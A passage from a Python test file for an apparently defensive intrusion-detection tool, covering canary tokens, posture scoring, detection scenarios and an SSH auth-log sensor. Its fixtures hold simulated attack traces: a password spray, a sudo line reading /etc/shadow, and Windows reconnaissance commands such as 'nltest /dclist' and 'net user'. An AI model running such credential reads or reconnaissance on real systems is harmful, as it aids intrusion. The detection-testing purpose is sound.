        url = f"http://127.0.0.1:{info['port']}/t/{token['id']}"
        with urllib.request.urlopen(url, timeout=5) as response:
            assert response.status == 200
    finally:
        thread.join(timeout=5)
        server.server_close()
    store = tmp_path / "events.jsonl"
    result = canary_tokens.collect_http_hits(tmp_path, store)
    assert result["appended"] == 1
    row = json.loads(store.read_text().splitlines()[-1])
    assert row["source"] == "canary"
    assert row["alert_id"] == f"canary:http:{token['id']}"


# ---------------------------------------------------------------------------
# posture
# ---------------------------------------------------------------------------

_FAKE_HOST_POSTURE = {
    "ok": True, "supported": True,
    "controls": [{"control": "wdac", "state": "enforced", "detail": "1 policy"}],
    "gaps": [], "recommendations": [],
}


def test_posture_empty_root_reports_gaps(tmp_path):
    res = posture.assess(tmp_path, skip_host=True)
    assert res["ok"] is True
    assert res["layers"]["detect"] is False
    assert res["layers"]["deceive"] is False
    assert res["layers"]["treat"] is False
    assert res["layers"]["contain"] is True
    assert res["score"] == 25
    joined = " ".join(res["gaps"])
    assert "event store" in joined and "canary files" in joined
    assert "canary tokens" in joined and "canary accounts" in joined
    controls = {c["control"]: c for c in res["controls"]}
    assert controls["host_enforcement"]["state"] == "skipped"
    assert controls["swarm_detectors"]["state"] == "ready"


def test_posture_ready_root_scores_full(tmp_path):
    store = tmp_path / "data" / "events.jsonl"
    store.parent.mkdir(parents=True)
    store.write_text(json.dumps({"ts": _ts(5), "kind": "process",
                                 "process": "cmd.exe"}) + "\n")
    canary.deploy(tmp_path, randomize=False)
    canary_tokens.create(tmp_path, "credential",
                         base_url="http://collector:8088")
    watch.write_heartbeat(tmp_path, {"verdict": "clean", "top_score": 0,
                                     "findings": []})
    (tmp_path / "config.json").write_text(json.dumps({
        "canary": {"accounts": ["svc-decoy"],
                   "spns": ["MSSQLSvc/svc-sql.corp.local:1433"]}}))
    res = posture.assess(tmp_path, host_posture=_FAKE_HOST_POSTURE)
    assert res["layers"] == {"detect": True, "deceive": True,
                             "contain": True, "treat": True}
    assert res["score"] == 100 and res["gaps"] == []
    controls = {c["control"]: c for c in res["controls"]}
    assert controls["canary_tokens"]["state"] == "deployed"
    assert "credential=1" in controls["canary_tokens"]["detail"]
    assert controls["enforcement"]["state"] == "armed"
    assert controls["auto_approve_findings"]["state"] == "configured"
    assert controls["host_wdac"]["state"] == "enforced"
    assert controls["watch_heartbeat"]["state"] == "fresh"
    assert controls["canary_spns"]["state"] == "configured"


def test_posture_killswitch_and_disabled_enforcement(tmp_path):
    killswitch.set_global(tmp_path, True, "drill")
    res = posture.assess(tmp_path, skip_host=True)
    assert res["layers"]["contain"] is False
    assert any("kill switch" in g for g in res["gaps"])
    controls = {c["control"]: c for c in res["controls"]}
    assert controls["kill_switch"]["state"] == "engaged"

    (tmp_path / "config.json").write_text(json.dumps({
        "enforcement": {"enabled": False}}))
    killswitch.set_global(tmp_path, False)
    res = posture.assess(tmp_path, skip_host=True)
    controls = {c["control"]: c for c in res["controls"]}
    assert controls["enforcement"]["state"] == "disabled"
    assert any("not armed" in g for g in res["gaps"])


def test_posture_unsupported_host_and_gaps_passthrough(tmp_path):
    unsupported = {"ok": False, "supported": False, "error": "no powershell"}
    res = posture.assess(tmp_path, host_posture=unsupported)
    assert res["layers"]["treat"] is False
    assert any("host enforcement posture unavailable" in g for g in res["gaps"])
    with_gaps = dict(_FAKE_HOST_POSTURE, gaps=["no active WDAC policy"],
                     recommendations=["deploy WDAC"])
    res = posture.assess(tmp_path, host_posture=with_gaps)
    assert res["layers"]["treat"] is False
    assert "no active WDAC policy" in res["gaps"]
    assert "deploy WDAC" in res["recommendations"]


# ---------------------------------------------------------------------------
# eval swarm
# ---------------------------------------------------------------------------

def test_eval_swarm_all_scenarios_pass():
    result = evals_swarm.run()
    assert result["ok"] is True
    assert result["passed"] == result["total"] == len(evals_swarm.SCENARIOS)
    names = {item["name"] for item in result["scenarios"]}
    assert {"clean_host_store", "agent_churn", "scan_and_fanout",
            "branching", "local_spray", "estate_burst_and_spray",
            "edge_probe_burst", "credential_canary",
            "containment_proposals"} <= names


def test_eval_swarm_name_filter():
    result = evals_swarm.run(["credential_canary"])
    assert result["total"] == 1 and result["ok"] is True
    assert result["scenarios"][0]["name"] == "credential_canary"
    assert evals_swarm.run(["nope"])["ok"] is False


# ---------------------------------------------------------------------------
# Linux auth sensor plugin (mixed estates)
# ---------------------------------------------------------------------------

def test_linux_auth_sensor_plugin_feeds_swarm_spray(tmp_path, monkeypatch):
    from plasma import plugin_api, plugin_host, plugins

    source = (Path(__file__).resolve().parent.parent / "examples" / "plugins"
              / "linux-auth-sensor")
    manifest = plugin_api.load_manifest(source)
    assert plugin_api.validate_manifest(manifest, source) == []
    auth = tmp_path / "auth.log"
    users = ["alice", "bob", "carol", "dave", "erin", "frank", "grace",
             "heidi"]
    lines = [
        f"Dec 30 14:0{index}:00 web1 sshd[42{index}]: "
        f"Failed password for {users[index]} from 203.0.113.5 port 5{index} ssh2"
        for index in range(8)
    ]
    lines.append("Dec 30 14:10:00 web1 sshd[4300]: Accepted publickey for "
                 "ops from 198.51.100.4 port 5555 ssh2")
    lines.append("Dec 30 14:11:00 web1 sudo: ops : TTY=pts/0 ; "
                 "PWD=/home/ops ; USER=root ; COMMAND=/bin/cat /etc/shadow")
    lines.append("Dec 30 14:12:00 web1 CRON[999]: pam_unix(cron:session): "
                 "session opened for user root")
    auth.write_text("\n".join(lines) + "\n")
    monkeypatch.setenv("PLASMA_AUTH_LOG", str(auth))
    monkeypatch.setenv("PLASMA_AUTH_HOST", "web1")
    root = tmp_path / "root"
    plugins.install(root, source, allow_unsigned=True, enable=True)
    store = tmp_path / "events.jsonl"
    result = plugin_host.run_sensor(root, "linux-auth-sensor",
                                    out_events=store, timeout_seconds=30)
    assert result["ok"] is True and result["written"] == 10
    rows = [json.loads(line) for line in store.read_text().splitlines()]
    assert sum(1 for row in rows if row["kind"] == "auth"
               and row["event_id"] == 4625) == 8
    assert any(row.get("process") == "sudo" for row in rows)
    findings = swarm.scan_rows(rows)
    spray = [f for f in findings if f["type"] == "swarm_spray_local"]
    assert spray and spray[0]["source"] == "203.0.113.5"
    assert spray[0]["distinct_users"] == 8


# ---------------------------------------------------------------------------
# CLI wiring
# ---------------------------------------------------------------------------

def test_cli_swarm_scan_and_indicators(tmp_path, capsys):
    store = tmp_path / "events.jsonl"
    commands = ["get-childitem", "whoami /all", "ipconfig /all", "net user",
                "systeminfo", "tasklist", "get-service", "query user",
                "nltest /dclist", "get-localgroup"]
    rows = [_proc(300 - index * 10, cmdline=f"powershell -Command {command}")
            for index, command in enumerate(commands)]
    store.write_text("".join(json.dumps(row) + "\n" for row in rows))
    assert cli.main(["swarm", "scan", "--events", str(store)]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["ok"] is True and out["counts"]["swarm_churn"] == 1
    assert cli.main(["swarm", "scan", "--events", str(tmp_path / "missing")]) == 1
    capsys.readouterr()
    findings = tmp_path / "findings.json"
    findings.write_text(json.dumps({"findings": [
        {"type": "estate_spray_swarm", "score": 9, "source": "203.0.113.50",
         "hosts": ["WS1", "WS2"]}]}))
    assert cli.main(["swarm", "indicators", "--findings", str(findings)]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["ok"] is True and out["count"] == 1
    assert out["sources"][0]["value"] == "203.0.113.50"
    assert cli.main(["swarm", "indicators",
                     "--findings", str(tmp_path / "missing.json")]) == 1


def test_cli_swarm_estate(tmp_path, capsys):
    keys = _bucket_keys(12)
    body = {
        "schema": estate.SCHEMA, "kind": "estate-edge-ledger",
        "generated_at": _ts(0), "window_minutes": 60, "hosts": {},
        "users": {}, "processes": {}, "hashes": {}, "hash_hosts": {},
        "truncated": {},
        "activity": {"bucket_minutes": 5,
                     "rows": {**{k: 1 for k in keys}, keys[-1]: 200}},
    }
    estate.sign_ledger(body)
    ledger_path = tmp_path / "estate.json"
    ledger_path.write_text(json.dumps(body))
    assert cli.main(["swarm", "estate", "--ledger", str(ledger_path)]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["ok"] is True and out["count"] == 1
    assert out["findings"][0]["type"] == "estate_swarm_burst"
    assert cli.main(["swarm", "estate",
                     "--ledger", str(tmp_path / "missing.json")]) == 1


def test_cli_edge_ingest_and_scan(tmp_path, capsys):
    base = _now()
    log = tmp_path / "access.log"
    lines = [json.dumps({
        "ts": (base - timedelta(seconds=100 - index * 2)).isoformat(),
        "src_ip": "198.51.100.7", "method": "GET",
        "path": f"/admin/{index}", "status": 404}) for index in range(30)]
    log.write_text("\n".join(lines) + "\n")
    store = tmp_path / "events.jsonl"
    assert cli.main(["edge", "ingest", str(log), "--events", str(store),
                     "--host", "edge1"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["ok"] is True and out["written"] == 30
    assert cli.main(["edge", "scan", "--events", str(store)]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["counts"]["edge_swarm_enum"] == 1
    assert cli.main(["edge", "ingest", str(tmp_path / "nope.log"),
                     "--events", str(store)]) == 1
    capsys.readouterr()
    assert cli.main(["edge", "scan", "--events", str(tmp_path / "nope")]) == 1


def test_cli_posture_and_eval_swarm(tmp_path, capsys):
    assert cli.main(["posture", "--root", str(tmp_path), "--offline"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["ok"] is True and "layers" in out and out["gaps"]
    assert cli.main(["eval", "swarm"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["ok"] is True and out["passed"] == out["total"]
    assert cli.main(["eval", "swarm", "--name", "clean_host_store"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["total"] == 1
    assert cli.main(["eval", "swarm", "--name", "nope"]) == 1
